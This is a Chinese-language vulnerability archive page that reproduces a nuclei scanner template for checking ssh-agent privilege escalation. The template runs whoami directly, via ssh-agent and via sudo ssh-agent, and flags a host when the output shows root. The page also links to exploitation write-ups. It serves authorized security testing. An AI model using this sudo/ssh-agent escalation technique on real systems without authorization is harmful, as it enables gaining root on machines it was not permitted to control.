---
title: 'privesc-ssh-agent: ssh-agent - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ssh-agent
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-ssh-agent.yaml
biupoc_url: https://poc.biu.life/ti/astk3LqqA_b3Yku-4XRQ3EjXRuGGj4v8nqXLPk2nqddJzA6kEGkluUoAH8lPO0iDhMvDwqH1PLktFc9Pty3unpP9
references:
- https://gtfobins.org/gtfobins/ssh-agent/
- https://www.halfdog.net/Security/2017/SshAgentGainGroupPrivileges/
- https://dev.to/okba_elkantara/exploiting-the-sshauthsock-variable-for-privilege-escalation-via-fake-ssh-agent-424f
- https://okba-sec.hashnode.dev/practical-tips-for-exploiting-sshauthsock-successfully
- https://grahamhelton.com/blog/ssh-agent
- https://www.sentinelone.com/vulnerability-database/cve-2023-28531/
- https://github.com/b4rdia/HackTricks/blob/master/linux-hardening/privilege-escalation/ssh-forward-agent-exploitation.md
- https://smallstep.com/blog/ssh-agent-explained/
---

# privesc-ssh-agent: ssh-agent - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/astk3LqqA_b3Yku-4XRQ3EjXRuGGj4v8nqXLPk2nqddJzA6kEGkluUoAH8lPO0iDhMvDwqH1PLktFc9Pty3unpP9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ssh-agent
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ssh-agent is a program that helps manage and store private keys used for SSH authentication. It is often used to hold the decrypted private keys in memory, allowing for seamless authentication to remote servers without the need to re-enter passphrases for the keys.

## PoC

```yaml
id: privesc-ssh-agent

info:
  name: ssh-agent - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    ssh-agent is a program that helps manage and store private keys used for SSH authentication. It is often used to hold the decrypted private keys in memory, allowing for seamless authentication to remote servers without the need to re-enter passphrases for the keys.
  reference:
    - https://gtfobins.github.io/gtfobins/ssh-agent/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,ssh-agent,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      ssh-agent whoami

  - engine:
      - sh
      - bash
    source: |
      sudo ssh-agent whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a0047304502204e2fb64b9b5adb5fcdf7db3b287f52fef8feb7a65d1908b39e58e00c345c8514022100c16edc7143fda13e12eed4dbce5115586cc5afb90980f6fc42e35204df70316b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-ssh-agent-ssh-agent-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-ssh-agent-ssh-agent-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-ssh-agent.yaml
- https://gtfobins.org/gtfobins/ssh-agent/
- https://www.halfdog.net/Security/2017/SshAgentGainGroupPrivileges/
- https://dev.to/okba_elkantara/exploiting-the-sshauthsock-variable-for-privilege-escalation-via-fake-ssh-agent-424f
- https://okba-sec.hashnode.dev/practical-tips-for-exploiting-sshauthsock-successfully
- https://grahamhelton.com/blog/ssh-agent
- https://www.sentinelone.com/vulnerability-database/cve-2023-28531/
- https://github.com/b4rdia/HackTricks/blob/master/linux-hardening/privilege-escalation/ssh-forward-agent-exploitation.md
- https://smallstep.com/blog/ssh-agent-explained/
